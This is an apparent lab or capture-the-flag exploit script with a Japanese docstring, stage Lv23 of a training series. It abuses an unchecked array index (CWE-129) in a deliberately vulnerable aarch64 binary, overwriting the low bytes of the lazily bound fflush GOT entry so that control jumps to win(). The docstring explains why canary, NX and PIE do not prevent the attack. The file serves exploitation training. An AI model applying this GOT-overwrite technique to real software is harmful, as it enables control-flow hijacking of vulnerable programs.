"""Lv23: 範囲検査の無い添字（CWE-129）で未解決 GOT を書き換える。

`grid[i] = v` の i を誰も検査しない。i は**相対オフセット**なので PIE のベースで
打ち消し合い、リーク無しで .bss の外（下の .got.plt）を 1 バイトずつ書ける。
`-z lazy`（部分 RELRO）なので fflush の GOT はまだ自分の PLT の遅延スタブを
指したまま。そこを win() に向け替えれば、最後の fflush(stdout) で win が走る。

**書くのは下位バイトだけ。** aarch64 はページが 64KB なので PIE のベースは下位
16 ビットが 0 になり、GOT の上位バイト（= ベース）はそのままでよい。実測では
2 バイトの書き換えで届く（上位 6 バイトは元のまま）。ベースそのものは
/proc/<pid>/maps から読み、未解決 GOT の実際の値も /proc/<pid>/mem で見てから
違うバイトだけを書く（仮定を置かないので、4KB ページの機械でも動く）。

canary はリターンアドレスしか守らず、NX はコード再利用を止めず、PIE は相対書き込みを
止めない —— 範囲検査の欠如（CWE-129）を止めるのは呼び出し側の検査だけ、というのが
この段階の結論。
"""
from .common import *  # noqa: F401,F403

from aarch64qemu import guest_base, read_guest, read_guest_when

from . import marker as stage_marker

PTR = 8


def run() -> bool:
    from .registry import LEVELS

    e = LEVELS["Lv23"]
    binary, use_aslr = e["binary"], e["aslr"]
    elf = ELF(f"./{binary}", checksec=False)
    win, grid, got = elf.sym["win"], elf.sym["grid"], elf.got["fflush"]

    io = spawn(binary, no_aslr=not use_aslr)
    base = guest_base(binary, io.pid)
    if base is None:
        log.failure("ゲストのベースを maps から取れない")
        io.close()
        return False
    # リロケート済みの値（>= base）が来るまで待つ。read_guest は「安定」しか見ないので、
    # ローダが書く前のリンク時の値を掴むと偽の FAIL になる（実測 x64: 0x1070）。
    raw = read_guest_when(io.pid, base + got, PTR, lambda v: v >= base)
    if raw is None:
        log.failure("未解決 GOT を /proc/<pid>/mem から読めない")
        io.close()
        return False
    orig = int.from_bytes(raw, "little")
    target = base + win
    log.info(f"base={base:#x} win={target:#x} fflush@got(未解決)={orig:#x} grid={grid:#x}")
    if orig in (0, target):
        log.failure("未解決 GOT の値が想定外（すでに解決済み？ -z lazy でビルドした？）")
        io.close()
        return False

    wrote = []
    for k in range(PTR):
        if (orig >> (8 * k)) & 0xFF == (target >> (8 * k)) & 0xFF:
            continue
        idx, val = got + k - grid, (target >> (8 * k)) & 0xFF
        io.sendline(f"{idx}".encode())
        io.sendline(f"{val}".encode())
        wrote.append(f"byte{k}={val:#04x}@grid[{idx}]")
    log.info(f"書き換えたのは下位 {len(wrote)} バイト（上位 {PTR - len(wrote)} バイトはベースのまま）: "
             + ", ".join(wrote))

    io.shutdown("send")                   # EOF → ループ脱出 → fflush(stdout) → win()
    out = io.recvall(timeout=5).decode(errors="replace")
    rc = io.poll()
    io.close()
    print(out[-300:])
    log.info(f"exit status = {rc}")
    return stage_marker(23) in out and rc == 0
